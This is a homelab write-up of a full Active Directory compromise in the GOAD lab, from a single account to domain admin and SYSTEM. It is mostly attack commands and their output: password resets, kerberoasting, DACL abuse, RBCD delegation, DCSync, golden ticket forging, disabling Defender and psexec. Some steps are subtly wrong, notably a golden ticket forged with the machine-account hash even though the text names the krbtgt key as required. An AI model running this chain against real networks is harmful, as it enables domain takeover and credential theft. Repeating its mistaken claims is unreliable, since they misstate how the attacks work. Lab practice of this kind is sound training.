---
title: GOAD - Attacking the Domain and Laterally Moving
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
Continuing from last sections enumeration, we start by looking at bloodhound for our newly compromised account

We can change the password of `jaime.lannister`

![BloodHound: tywin.lannister has ForceChangePassword over jaime.lannister](/assets/images/goad/bloodhound-tywin-forcechangepassword-jaime.png)


Bloodhound has some helpful tooltips, showing us how to abuse each privilege. For this one we can run the following command to the accounts password. 

```bash
net rpc password "jaime.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"tywin.lannister"%"powerkingftw135" -S "192.168.56.10"
```


After compromising jaime, we can see what privileges she has: 


![BloodHound: jaime.lannister has GenericWrite over joffrey.baratheon](/assets/images/goad/bloodhound-jaime-genericwrite-joffrey.png)


GenericWrite allows us to write some attributes of the target. So we can write an SPN into joffrey's account, which makes him kerberoastable. Once he has a SPN, we request a ticket, and it comes back encrypted with his password hash which we can crack offline. 

```bash
./targetedKerberoast.py -v -d sevenkingdoms.local -u jaime.lannister -p 'Fak3P@ssword' --dc-ip 192.168.56.10
```

```text
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (joffrey.baratheon)
[+] Printing hash for (joffrey.baratheon)
$krb5tgs$23$*joffrey.baratheon$SEVENKINGDOMS.LOCAL$sevenkingdoms.local/joffrey.baratheon*$564488abe83d78207b52a2143e46a6ed7f5f325fb043c04673a862ee98ca440e580390e87989ff7f9aba57a9b3a889ec49e04025d4aa82147b74a70cdebe18a153aaaf37...
[VERBOSE] SPN removed successfully for (joffrey.baratheon)
```

Cracking the hash with hashcat reveals the password is `1killerlion`


Now we continue down the line, and notice that joffrey has writedacl permissions on tyron.lannister



![BloodHound: joffrey.baratheon has WriteDacl over tyron.lannister](/assets/images/goad/bloodhound-joffrey-writedacl-tyron.png)


We can grant tyron.lannister GenericAll permissions, then do a force change password against him using the WriteDacl permissions.

```bash
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'joffrey.baratheon' -target 'tyron.lannister' 'sevenkingdoms.local'/'joffrey.baratheon':'1killerlion'
```

```text
[*] DACL backed up to dacledit-20261216-165609.bak
[*] DACL modified successfully!
```


Now we change the password:
```bash
net rpc password "tyron.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"joffrey.baratheon"%"1killerlion" -S "192.168.56.10"
```


```console
$ nxc smb 192.168.56.10 -u tyron.lannister -p "Fak3P@ssword"
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\tyron.lannister:Fak3P@ssword
```

and get access!


![BloodHound: tyron.lannister has AddSelf over the Small Council group](/assets/images/goad/bloodhound-tyron-addself-small-council.png)


tyron has the ability to write himself into the small council group, so lets do it. 


```bash
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u tyron.lannister -p 'Fak3P@ssword' add groupMember "Small Council" tyron.lannister
```

```console
[+] tyron.lannister added to Small Council

$ net rpc group members "Small Council" -U 'sevenkingdoms.local/tyron.lannister%Fak3P@ssword' -S 192.168.56.10
SEVENKINGDOMS\cersei.lannister
SEVENKINGDOMS\tyron.lannister
SEVENKINGDOMS\robert.baratheon
SEVENKINGDOMS\renly.baratheon
SEVENKINGDOMS\stannis.baratheon
SEVENKINGDOMS\petyer.baelish
SEVENKINGDOMS\lord.varys
SEVENKINGDOMS\maester.pycelle
```

Ok, added! Moving down the chain, we can see small council has the rights to add a member to another group. 


![BloodHound: the Small Council group has AddMember over the DragonStone group](/assets/images/goad/bloodhound-small-council-addmember-dragonstone.png)


```bash
net rpc group addmem "DragonStone" "tyron.lannister" -U "sevenkingdoms.local"/"tyron.lannister"%"Fak3P@ssword" -S "192.168.56.10"
```

```console
$ net rpc group members "DragonStone" -U 'sevenkingdoms.local/tyron.lannister%Fak3P@ssword' -S 192.168.56.10
SEVENKINGDOMS\tyron.lannister
```


Continuing...


![BloodHound: the DragonStone group has WriteOwner over the Kingsguard group](/assets/images/goad/bloodhound-dragonstone-writeowner-kingsguard.png)

This is a 3 step process for exploiting this misconfiguration. We must:
1. Make ourselves the owner of Kingsguard
2. Grant ourselves a useful permission on it
3. Add ourselves as a member of the group

First we make ourselves the owner:
```bash
impacket-owneredit -action write -new-owner 'tyron.lannister' -target 'KINGSGUARD' 'sevenkingdoms.local'/'tyron.lannister':'Fak3P@ssword' -dc-ip '192.168.56.10'
```
```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Current owner information below
[*] - SID: S-1-5-21-158506862-4270856789-2850283384-1000
[*] - sAMAccountName: vagrant
[*] - distinguishedName: CN=vagrant,CN=Users,DC=sevenkingdoms,DC=local
[*] OwnerSid modified successfully!
```

Second we grant ourselves permissions on it:
```bash
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'tyron.lannister' -target-dn 'CN=KINGSGUARD,OU=CROWNLANDS,DC=SEVENKINGDOMS,DC=LOCAL' 'sevenkingdoms.local'/'tyron.lannister':'Fak3P@ssword'
```
```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

/usr/share/doc/python3-impacket/examples/dacledit.py instead.
  with codecs.open(self.filename, 'w', 'utf-8') as
[*] DACL backed up to dacledit-20261218-220147.bak
[*] DACL modified successfully!
```

Now we can add ourselves to the group, the same way we did earlier with `bloodyad`

```bash
bloodyad --host 192.168.56.10 -d sevenkingdoms.local -u tyron.lannister -p 'Fak3P@ssword' add groupMember "Kingsguard" tyron.lannister
```
```text
[+] tyron.lannister added to Kingsguard
```



Okay, next chain we have GenericAll permissions on `stannis.baratheon`, so lets change their password. 

![BloodHound: the Kingsguard group has GenericAll over stannis.baratheon](/assets/images/goad/bloodhound-kingsguard-genericall-stannis.png)

```bash
net rpc password "stannis.baratheon" "Fak3P@ssword" -U "sevenkingdoms.local"/"tyron.lannister"%"Fak3P@ssword" -S "192.168.56.10"
```
```console
$ nxc smb 192.168.56.10 -u stannis.baratheon -p "Fak3P@ssword"
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\stannis.baratheon:Fak3P@ssword
```


Onto our last chain, yay!

![BloodHound: stannis.baratheon has GenericAll over the KINGSLANDING computer and is MemberOf the Small Council](/assets/images/goad/bloodhound-stannis-genericall-dc.png)


Stannis has genericall permissions against the DC computer. The way we exploit this is by making ourselves authenticate as the computer. Once we act as the computer, we can simply DCSync, get every hash in the domain and root it. So lets do it!


We do this in 3 steps


1. We create an attacker-controlled computer account and add it via impacket's `addcomputer.py` script.

```bash
impacket-addcomputer -method LDAPS -computer-name "KALI-ATTACKER$" -computer-pass "Fak3P@ssword" -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Fak3P@ssword'
```
```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account KALI-ATTACKER$ with password Fak3P@ssword.
```

We arent adding anything to the domain yet, just creating on our local system.


2. Configure the target object so the attacker-controlled computer delegates to it. 

```bash
impacket-rbcd -delegate-from 'KALI-ATTACKER$' -delegate-to "KINGSLANDING$" -action write -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Fak3P@ssword'
```
```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] KALI-ATTACKER$ can now impersonate users on KINGSLANDING$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     KALI-ATTACKER$   (S-1-5-21-158506862-4270856789-2850283384-1123)
```



3. Get the service ticket for the service name we want to pretend to be admin for. 

```bash
impacket-getST -spn 'host/kingslanding.sevenkingdoms.local' -impersonate 'Administrator' -dc-ip 192.168.56.10 'sevenkingdoms.local/KALI-ATTACKER$:Fak3P@ssword'
```

Now that we have the admin account's ticket, we can do a DCSync attack and root the domain

First export the ticket so we can pass it to impacket commands:
```bash
export KRB5CCNAME='Administrator@host_kingslanding.sevenkingdoms.local@SEVENKINGDOMS.LOCAL.ccache'
```


So we pass the ticket with secretsdump to get the Administrator hash

```bash
impacket-secretsdump -k -no-pass -use-vss -dc-ip 192.168.56.10 'sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local'
```

The output is difficult to read, but we get the machine-account hash for kingslanding (ntlm, aes, cbc, etc), NTLM is what we are interested in (at the bottom)

```text
SEVENKINGDOMS\KINGSLANDING$:aes256-cts-hmac-sha1-96:1335cb0e6887fbcd9abf1938a27e4bb49a87e90e6398...
SEVENKINGDOMS\KINGSLANDING$:aes128-cts-hmac-sha1-96:ccc0f4c9f1b93bf5c027b41af594f86c
SEVENKINGDOMS\KINGSLANDING$:des-cbc-md5:bce54f7c8562a1f1
SEVENKINGDOMS\KINGSLANDING$:plain_password_hex:9d4223c081cde9fc7945dac6697cb6f8a46ae6afd4c3f4c0...
SEVENKINGDOMS\KINGSLANDING$:aad3b435b51404eeaad3b435b51404ee:bb1a6d0a8f85beef6150ada401bc9e00:::
```


Now we can DCSync properly

```console
$ nxc smb 192.168.56.10 -u 'KINGSLANDING$' -H 'bb1a6d0a8f85beef6150ada401bc9e00' --ntds
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\KINGSLANDING$:bb1a6d0a8f85beef6150ada401bc9e00
SMB  192.168.56.10  445  KINGSLANDING  [-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
SMB  192.168.56.10  445  KINGSLANDING  [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB  192.168.56.10  445  KINGSLANDING  Administrator:500:aad3b435b51404eeaad3b435b51404ee:c66d72021a2d4744409969a581a1705e:::
SMB  192.168.56.10  445  KINGSLANDING  Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB  192.168.56.10  445  KINGSLANDING  krbtgt:502:aad3b435b51404eeaad3b435b51404ee:f9fa80ad525c35c7226c5ee7d8816a56:::
SMB  192.168.56.10  445  KINGSLANDING  vagrant:1000:aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b:::
SMB  192.168.56.10  445  KINGSLANDING  tywin.lannister:1112:aad3b435b51404eeaad3b435b51404ee:af52e9ec3471788111a6308abff2e9b7:::
SMB  192.168.56.10  445  KINGSLANDING  jaime.lannister:1113:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  cersei.lannister:1114:aad3b435b51404eeaad3b435b51404ee:c247f62516b53893c7addcf8c349954b:::
SMB  192.168.56.10  445  KINGSLANDING  tyron.lannister:1115:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  robert.baratheon:1116:aad3b435b51404eeaad3b435b51404ee:9029cf007326107eb1c519c8ea60dbe:::
SMB  192.168.56.10  445  KINGSLANDING  joffrey.baratheon:1117:aad3b435b51404eeaad3b435b51404ee:3b60abbc25770511334b3829866b08f1:::
SMB  192.168.56.10  445  KINGSLANDING  renly.baratheon:1118:aad3b435b51404eeaad3b435b51404ee:1e9ed4fc99088768eed631acfcd49bce:::
SMB  192.168.56.10  445  KINGSLANDING  stannis.baratheon:1119:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  petyer.baelish:1120:aad3b435b51404eeaad3b435b51404ee:6c439acfa121a821552568b086c8d210:::
SMB  192.168.56.10  445  KINGSLANDING  lord.varys:1121:aad3b435b51404eeaad3b435b51404ee:52ff2a79823d81d6a3f4f8261d7acc59:::
SMB  192.168.56.10  445  KINGSLANDING  maester.pycelle:1122:aad3b435b51404eeaad3b435b51404ee:9a2a96fa3ba6564e755e8d455c007952:::
SMB  192.168.56.10  445  KINGSLANDING  KINGSLANDING$:1001:aad3b435b51404eeaad3b435b51404ee:bb1a6d0a8f85beef6150ada401bc9e00:::
SMB  192.168.56.10  445  KINGSLANDING  KALI-ATTACKER$:1123:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  NORTH$:1104:aad3b435b51404eeaad3b435b51404ee:5ebeba938a3ea780460349d6a39cd29e:::
SMB  192.168.56.10  445  KINGSLANDING  [+] Dumped 18 NTDS hashes to /home/kali/.nxc/logs/ntds/KINGSLANDING_192.168.56.10_2026-12-19...
```

And thats game over. 

At this point, I can do whatever I want with the domain. Installing rootkits, deleting/tampering with logs, and so on. 

For demonstration purposes, I'll create a golden ticket as the last step in this blog. 

We need 3 ingredients:
1. krbtgt key
2. domain SID
3. domain FQDN


We're just missing the SID, so lets get that now

```bash
impacket-lookupsid 'sevenkingdoms.local/KINGSLANDING$@192.168.56.10' -hashes ':bb1a6d0a8f85beef6150ada401bc9e00'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Brute forcing SIDs at 192.168.56.10
[*] StringBinding ncacn_np:192.168.56.10[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-158506862-4270856789-2850283384
```

Now we can forge the ticket

```bash
impacket-ticketer -nthash "bb1a6d0a8f85beef6150ada401bc9e00" -domain-sid S-1-5-21-158506862-4270856789-2850283384 -domain sevenkingdoms.local Administrator
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for sevenkingdoms.local/Administrator
[*]     PAC_LOGON_INFO
[*]     PAC_CLIENT_INFO_TYPE
[*]     EncTicketPart
[*]     EncAsRepPart
[*] Signing/Encrypting final ticket
[*]     EncTicketPart
[*]     EncASRepPart
[*] Saving/Updating ticket in Administrator.ccache
```


We can now edit any service, group, etc with our golden ticket.

I was having a really hard time with antivirus. So I had to go back up, grab the administrator hash, evil-winrm in, disable windows AV, and then psexec in using our hash to show RCE proof via PtT

```console
$ evil-winrm -i 192.168.56.10 -u Administrator -H c66d72021a2d4744409969a581a1705e
Evil-WinRM shell v4.1
Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\administrator\Documents> whoami
sevenkingdoms\administrator
```
```powershell
*Evil-WinRM* PS C:\> Set-MpPreference -DisableRealtimeMonitoring $true
*Evil-WinRM* PS C:\> Set-MpPreference -SubmitSamplesConsent NeverSend
*Evil-WinRM* PS C:\> Set-MpPreference -MAPSReporting Disable
```

```console
$ impacket-psexec -k -no-pass 'sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Requesting shares on kingslanding.sevenkingdoms.local.....
[*] Found writable share ADMIN$
[*] Uploading file djkfDYgj.exe
[*] Opening SVCManager on kingslanding.sevenkingdoms.local.....
[*] Creating service dJXr on kingslanding.sevenkingdoms.local.....
[*] Starting service dJXr.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.1935]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
nt authority\system
```
